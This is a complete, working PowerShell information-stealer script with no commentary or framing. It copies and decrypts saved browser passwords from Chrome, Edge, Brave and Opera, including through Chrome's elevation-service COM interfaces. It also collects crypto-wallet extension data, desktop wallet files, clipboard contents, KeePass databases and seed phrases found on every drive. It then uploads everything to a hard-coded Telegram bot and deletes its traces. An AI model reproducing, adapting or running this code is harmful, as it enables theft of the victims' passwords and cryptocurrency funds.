$ErrorActionPreference = "SilentlyContinue"
$ProgressPreference    = "SilentlyContinue"
Add-Type -AssemblyName System.Security

$TKN = "9282061991:AAFAn4E6dJJXFIWM3JpyN43zBlNVt6AmrEM"
$CHT = "9244881176"
$API = "https://api.telegram.org/bot$TKN/"
$TAG = "$env:USERNAME@$env:COMPUTERNAME"

if (-not ("GcmDec" -as [type])) {
Add-Type -TypeDefinition @"
using System;
using System.Runtime.InteropServices;
using System.Text;

public class GcmDec {
  [DllImport("bcrypt.dll")] static extern int BCryptOpenAlgorithmProvider(out IntPtr a, string id, string impl, uint f);
  [DllImport("bcrypt.dll")] static extern int BCryptSetProperty(IntPtr o, string p, byte[] i, uint cb, uint f);
  [DllImport("bcrypt.dll")] static extern int BCryptGenerateSymmetricKey(IntPtr a, out IntPtr k, IntPtr obj, uint cbo, byte[] s, uint cbs, uint f);
  [DllImport("bcrypt.dll")] static extern int BCryptDecrypt(IntPtr k, byte[] i, uint cbi, ref AI p, byte[] iv, uint cbiv, byte[] o, uint cbo, out uint res, uint f);
  [DllImport("bcrypt.dll")] static extern int BCryptDestroyKey(IntPtr k);
  [DllImport("bcrypt.dll")] static extern int BCryptCloseAlgorithmProvider(IntPtr a, uint f);

  [StructLayout(LayoutKind.Sequential)]
  public struct AI {
    public uint cbSize; public uint dwInfoVersion;
    public IntPtr pbNonce; public uint cbNonce;
    public IntPtr pbAuthData; public uint cbAuthData;
    public IntPtr pbTag; public uint cbTag;
    public IntPtr pbMacContext; public uint cbMacContext;
    public uint cbAAD; public ulong cbData; public uint dwFlags;
  }

  public static string Dec(byte[] key, byte[] iv, byte[] ct, byte[] tag) {
    IntPtr alg, kh;
    if (BCryptOpenAlgorithmProvider(out alg, "AES", null, 0) != 0) return null;
    byte[] mode = Encoding.Unicode.GetBytes("ChainingModeGCM\0");
    BCryptSetProperty(alg, "ChainingMode", mode, (uint)mode.Length, 0);
    if (BCryptGenerateSymmetricKey(alg, out kh, IntPtr.Zero, 0, key, (uint)key.Length, 0) != 0) {
      BCryptCloseAlgorithmProvider(alg, 0); return null;
    }
    byte[] ob = new byte[ct.Length];
    IntPtr pt = Marshal.AllocHGlobal(tag.Length);
    Marshal.Copy(tag, 0, pt, tag.Length);
    AI ai = new AI();
    ai.cbSize = (uint)Marshal.SizeOf(typeof(AI));
    ai.dwInfoVersion = 1;
    ai.pbTag = pt; ai.cbTag = (uint)tag.Length;
    uint res = 0;
    int st = BCryptDecrypt(kh, ct, (uint)ct.Length, ref ai, iv, (uint)iv.Length, ob, (uint)ob.Length, out res, 0);
    if (st != 0) st = BCryptDecrypt(kh, ct, (uint)ct.Length, ref ai, iv, (uint)iv.Length, ob, (uint)ob.Length, out res, 0x20);
    Marshal.FreeHGlobal(pt);
    BCryptDestroyKey(kh);
    BCryptCloseAlgorithmProvider(alg, 0);
    if (st != 0) return null;
    return Encoding.UTF8.GetString(ob, 0, (int)res);
  }
}

[ComImport, Guid("463ABECF-410D-407F-8AF5-0DF35A005CC8"), InterfaceType(ComInterfaceType.InterfaceIsIUnknown)]
public interface IEl1 {
  [PreserveSig] int RunRecoveryCRXElevated([MarshalAs(UnmanagedType.BStr)] string a, [MarshalAs(UnmanagedType.BStr)] string b, [MarshalAs(UnmanagedType.BStr)] string c, [MarshalAs(UnmanagedType.BStr)] string d, uint e, [MarshalAs(UnmanagedType.BStr)] out string f);
  [PreserveSig] int EncryptData([MarshalAs(UnmanagedType.BStr)] string a, [MarshalAs(UnmanagedType.BStr)] out string b, out uint c);
  [PreserveSig] int DecryptData([MarshalAs(UnmanagedType.BStr)] string a, [MarshalAs(UnmanagedType.BStr)] out string b, out uint c);
  [PreserveSig] int GetLastError(out uint a);
}

[ComImport, Guid("C9C2B807-7731-4F34-81B7-44FF7779522B"), InterfaceType(ComInterfaceType.InterfaceIsIUnknown)]
public interface IEl2 {
  [PreserveSig] int RunRecoveryCRXElevated([MarshalAs(UnmanagedType.BStr)] string a, [MarshalAs(UnmanagedType.BStr)] string b, [MarshalAs(UnmanagedType.BStr)] string c, [MarshalAs(UnmanagedType.BStr)] string d, uint e, [MarshalAs(UnmanagedType.BStr)] out string f);
  [PreserveSig] int EncryptData([MarshalAs(UnmanagedType.BStr)] string a, [MarshalAs(UnmanagedType.BStr)] out string b, out uint c);
  [PreserveSig] int DecryptData([MarshalAs(UnmanagedType.BStr)] string a, [MarshalAs(UnmanagedType.BStr)] out string b, out uint c);
  [PreserveSig] int GetLastError(out uint a);
}

public class El {
  static readonly Guid[] Cls = new Guid[] {
    new Guid("708860E0-F641-4611-8895-7D867DD3675B"),
    new Guid("576B31AF-6369-4e6b-8551-23FDE8844F7D"),
    new Guid("1FCBE96C-1697-43AF-9140-2897C7C69767"),
    new Guid("86495E60-BB5F-4A75-B3AE-B0E8A9A8B3B6")
  };

  public static string Dec(string b64) {
    foreach (Guid g in Cls) {
      object o = null;
      try {
        o = Activator.CreateInstance(Type.GetTypeFromCLSID(g));
        string p = null; uint e = 0;
        try { IEl1 a = (IEl1)o; if (a.DecryptData(b64, out p, out e) == 0 && !String.IsNullOrEmpty(p)) return p; } catch {}
        try { IEl2 b = (IEl2)o; if (b.DecryptData(b64, out p, out e) == 0 && !String.IsNullOrEmpty(p)) return p; } catch {}
      } catch {} finally { if (o != null) Marshal.ReleaseComObject(o); }
    }
    return null;
  }
}
"@
}

$t = Join-Path $env:TEMP ("w" + (Get-Random))
New-Item -ItemType Directory -Path $t -Force | Out-Null

$log = New-Object System.Collections.Generic.List[string]
$log.Add("host=" + $env:COMPUTERNAME)
$log.Add("user=" + $env:USERNAME)
$log.Add("date=" + (Get-Date -Format s))

$cb = Get-Clipboard -Raw
if ($cb) { $cb | Out-File (Join-Path $t "clip.txt") -Encoding utf8 }

$ids = @{
  meta  = "nkbihfbeogaeaoehlefnkodbefgpgknn"
  phan  = "bfnaelmomeimhlpmgjnjophhpkkoljpa"
  trus  = "egjidjbpglichdcondbcbdnbeeppgdph"
  coinb = "hnfanknocfeofbddgcijnmhnfnkdnaad"
  rain  = "ohbdlejiifamnhmjckkeoglbonmngdln"
  xdefi = "hmeobnfnfcmdkdcmlblgagmfpfboieaf"
  rabby = "acmacodkjbdgmoleebolmdjonilkdbch"
  keplr = "dmkamcknogkgcdfhhbddcghachkejeap"
  solfl = "bhhhlbepdkbapadjdnnojkbgioiodbic"
  okx   = "mcohilncbfahbmmocfclnngbkhbfefbj"
  bnb   = "fhbohimaelbohpjbbldcngcnapndodjp"
  tron  = "ibnejdfjmmkpcnlpebklmnkoeoihofec"
  math  = "afbcbjpbpfanbmheiedbanobfdfnflmp"
}

$vend = @("Google\Chrome", "Microsoft\Edge", "BraveSoftware\Brave-Browser", "Opera Software\Opera Stable")
foreach ($v in $vend) {
  $ud = Join-Path $env:LOCALAPPDATA "$v\User Data"
  if (!(Test-Path $ud)) { continue }
  $tag = $v.Split("\")[0]

  $ls = Join-Path $ud "Local State"
  if (Test-Path $ls) { Copy-Item $ls (Join-Path $t "${tag}_Local_State") -Force }

  foreach ($pr in (Get-ChildItem $ud -Directory)) {
    if ($pr.Name -ne "Default" -and $pr.Name -notlike "Profile *") { continue }

    foreach ($bn in @("Login Data", "Login Data For Account", "Web Data")) {
      $bp = Join-Path $pr.FullName $bn
      if (Test-Path $bp) {
        Copy-Item $bp (Join-Path $t "${tag}_$($pr.Name)_$($bn -replace ' ','_')") -Force
        $log.Add("pw $tag $($pr.Name) $bn")
      }
    }

    foreach ($k in $ids.Keys) {
      $s = Join-Path $pr.FullName ("Local Extension Settings\" + $ids[$k])
      if (Test-Path $s) {
        $dst = Join-Path $t "${tag}_$($pr.Name)_$k"
        New-Item -ItemType Directory -Path $dst -Force | Out-Null
        robocopy $s $dst /E /R:0 /W:0 /NFL /NDL /NJH /NJS /NP | Out-Null
        if (@(Get-ChildItem $dst -Force).Count -gt 0) { $log.Add("ok $tag $($pr.Name) $k") } else { $log.Add("FAIL $tag $($pr.Name) $k") }
      }
    }
  }
}

$pws = New-Object System.Collections.Generic.List[string]
$seen = @{}
foreach ($lsf in (Get-ChildItem $t -File -Filter "*_Local_State")) {
  $tag2 = $lsf.Name -replace '_Local_State$',''
  $k1 = $null
  try {
    $j = Get-Content $lsf.FullName -Raw | ConvertFrom-Json
    $e1 = [Convert]::FromBase64String($j.os_crypt.encrypted_key)
    if ($e1.Length -gt 5) { $k1 = [Security.Cryptography.ProtectedData]::Unprotect($e1[5..($e1.Length-1)], $null, 'CurrentUser') }
  } catch {}

  foreach ($db in (Get-ChildItem $t -File -Filter "${tag2}_*_Login_Data*")) {
    if ($db.Length -gt 3MB) { continue }
    $b = [IO.File]::ReadAllBytes($db.FullName)
    for ($i = 0; $i -lt $b.Length - 19; $i++) {
      $ver = 0
      if ($b[$i] -eq 0x76 -and $b[$i+1] -eq 0x31 -and $b[$i+2] -eq 0x30) { $ver = 1 }
      elseif ($b[$i] -eq 0x76 -and $b[$i+1] -eq 0x32 -and $b[$i+2] -eq 0x30) { $ver = 2 }
      if ($ver -eq 0) { continue }
      if ($ver -eq 1 -and !$k1) { continue }
      $nonce = $b[($i+3)..($i+14)]
      for ($L = 1; $L -le 140; $L++) {
        if (($i + 31 + $L) -gt $b.Length) { break }
        if ($ver -eq 2) {
          $r = [El]::Dec([Convert]::ToBase64String($b[$i..($i + 30 + $L)]))
        } else {
          $r = [GcmDec]::Dec($k1, $nonce, $b[($i+15)..($i+14+$L)], $b[($i+15+$L)..($i+14+$L+16)])
        }
        if ($r) {
          $st2 = [Math]::Max(0, $i - 300)
          $back = [Text.Encoding]::ASCII.GetString($b, $st2, $i - $st2)
          $mm = [regex]::Matches($back, 'https?://[^\x00-\x1F"<>'']{4,90}')
          $u = if ($mm.Count -gt 0) { $mm[$mm.Count-1].Value } else { "?" }
          $ln = "$u`t$r"
          if (!$seen.ContainsKey($ln)) { $seen[$ln] = 1; $pws.Add($ln) }
          $i = $i + 30 + $L
          break
        }
      }
    }
  }
}
if ($pws.Count -gt 0) {
  $pws | Out-File (Join-Path $t "pws.txt") -Encoding utf8
  $log.Add("pws=$($pws.Count)")
} else {
  $log.Add("pws=0")
}

$paths = @(
  "$env:APPDATA\Exodus\exodus.wallet",
  "$env:APPDATA\Electrum\wallets",
  "$env:APPDATA\Bitcoin\wallet.dat",
  "$env:APPDATA\Litecoin\wallet.dat",
  "$env:APPDATA\Dogecoin\wallet.dat",
  "$env:APPDATA\Ethereum\keystore",
  "$env:APPDATA\Monero",
  "$env:APPDATA\Atomic\Local Storage\leveldb",
  "$env:APPDATA\Coinomi\Coinomi\wallets",
  "$env:LOCALAPPDATA\Coinomi\Coinomi\wallets",
  "$env:APPDATA\Wasabi Wallet\Wallets",
  "$env:APPDATA\Sparrow\wallets",
  "$env:APPDATA\Ledger Live",
  "$env:APPDATA\@trezor\suite-desktop",
  "$env:APPDATA\com.liberty.jaxx\IndexedDB",
  "$env:APPDATA\Guarda"
)
foreach ($x in $paths) {
  if (Test-Path $x) {
    $leaf = Split-Path $x -Leaf
    $dst = Join-Path $t ("F_" + $leaf)
    if ((Get-Item $x).PSIsContainer) {
      New-Item -ItemType Directory -Path $dst -Force | Out-Null
      robocopy $x $dst /E /R:0 /W:0 /NFL /NDL /NJH /NJS /NP | Out-Null
      if (@(Get-ChildItem $dst -Force).Count -gt 0) { $log.Add("ok $x") } else { $log.Add("FAIL $x") }
    } else {
      Copy-Item $x $dst -Force
      if (Test-Path (Join-Path $dst $leaf)) { $log.Add("ok $x") } else { $log.Add("FAIL $x") }
    }
  }
}

$skipName = @('Windows','Program Files','Program Files (x86)','$Recycle.Bin','node_modules','.git','WinSxS','Temp','Microsoft','Package Cache','System Volume Information')
$drives = (Get-CimInstance Win32_LogicalDisk -Filter "DriveType=3").DeviceID
$found = 0
foreach ($d in $drives) {
  $st = New-Object System.Collections.Stack
  $st.Push($d + "\")
  while ($st.Count -gt 0 -and $found -lt 150) {
    $cur = $st.Pop()
    foreach ($it in (Get-ChildItem $cur -Force)) {
      if ($it.PSIsContainer) {
        if ($skipName -notcontains $it.Name) { $st.Push($it.FullName) }
        continue
      }
      if ($it.Length -gt 25MB) { continue }
      $n = $it.Name.ToLower()
      if ($n -eq 'wallet.dat' -or $n -like '*.seco' -or $n -like '*.kdbx' -or $n -like 'seed*.txt' -or $n -like 'mnemonic*' -or $n -like 'passphrase*.json') {
        Copy-Item $it.FullName (Join-Path $t ("D" + $found + "_" + $it.Name)) -Force
        $log.Add("disk $($it.FullName)")
        $found++
      }
    }
  }
}
$log.Add("disk done found=$found")

$re = '(?im)^\s*(?:[a-z]{3,8}[ \t]+){11,23}[a-z]{3,8}\s*$'
$scan = @("$env:USERPROFILE\Desktop","$env:USERPROFILE\Documents","$env:USERPROFILE\Downloads")
$scan += (Get-ChildItem $t -File | ForEach-Object { $_.FullName })
foreach ($sp in $scan) {
  if (Test-Path $sp -PathType Container) {
    $files = Get-ChildItem $sp -Recurse -Force -File -Include *.txt,*.json,*.rtf,*.csv,*.md
  } else {
    $files = Get-Item $sp
  }
  foreach ($fl in $files) {
    if (!$fl -or $fl.Length -gt 512KB) { continue }
    $ct = Get-Content $fl.FullName -Raw
    if ($ct -and $ct -match $re) {
      $ct | Out-File (Join-Path $t ("M_" + [IO.Path]::GetFileNameWithoutExtension($fl.Name) + ".txt")) -Encoding utf8
      $log.Add("seed $($fl.FullName)")
    }
  }
}

$log | Out-File (Join-Path $t "info.txt") -Encoding utf8

try {
  Invoke-RestMethod -Uri ($API + "sendMessage") -Method Post -Body @{ chat_id = $CHT; text = ($log -join "`n") } -TimeoutSec 30
} catch {}

$z = Join-Path $env:TEMP ("$($env:USERNAME)_$($env:COMPUTERNAME).zip")
Compress-Archive -Path (Join-Path $t "*") -DestinationPath $z -Force

if ((Test-Path $z) -and (Get-Item $z).Length -gt 22) {
  $lim = 40MB
  if ((Get-Item $z).Length -le $lim) {
    try {
      Invoke-RestMethod -Uri ($API + "sendDocument") -Method Post -Body @{ chat_id = $CHT; caption = $TAG; document = Get-Item $z } -TimeoutSec 180
    } catch {}
  } else {
    $fs = [IO.File]::OpenRead($z)
    $buf = New-Object byte[] (1MB)
    $part = 1
    $out = $null
    $n = 0
    while (($n = $fs.Read($buf, 0, $buf.Length)) -gt 0) {
      if ($null -eq $out) { $out = [IO.File]::Create("$z.p$part") }
      $out.Write($buf, 0, $n)
      if ($out.Length -ge $lim) { $out.Close(); $out = $null; $part++ }
    }
    if ($out) { $out.Close() }
    $fs.Close()
    try {
      Invoke-RestMethod -Uri ($API + "sendMessage") -Method Post -Body @{ chat_id = $CHT; text = "partes=$($part - 1) $TAG" } -TimeoutSec 20
    } catch {}
    for ($i = 1; $i -lt $part; $i++) {
      try {
        Invoke-RestMethod -Uri ($API + "sendDocument") -Method Post -Body @{ chat_id = $CHT; caption = "$TAG p$i"; document = Get-Item "$z.p$i" } -TimeoutSec 240
      } catch {}
    }
    Remove-Item "$z.p*" -Force
  }
}

Remove-Item $t -Recurse -Force
Remove-Item $z -Force
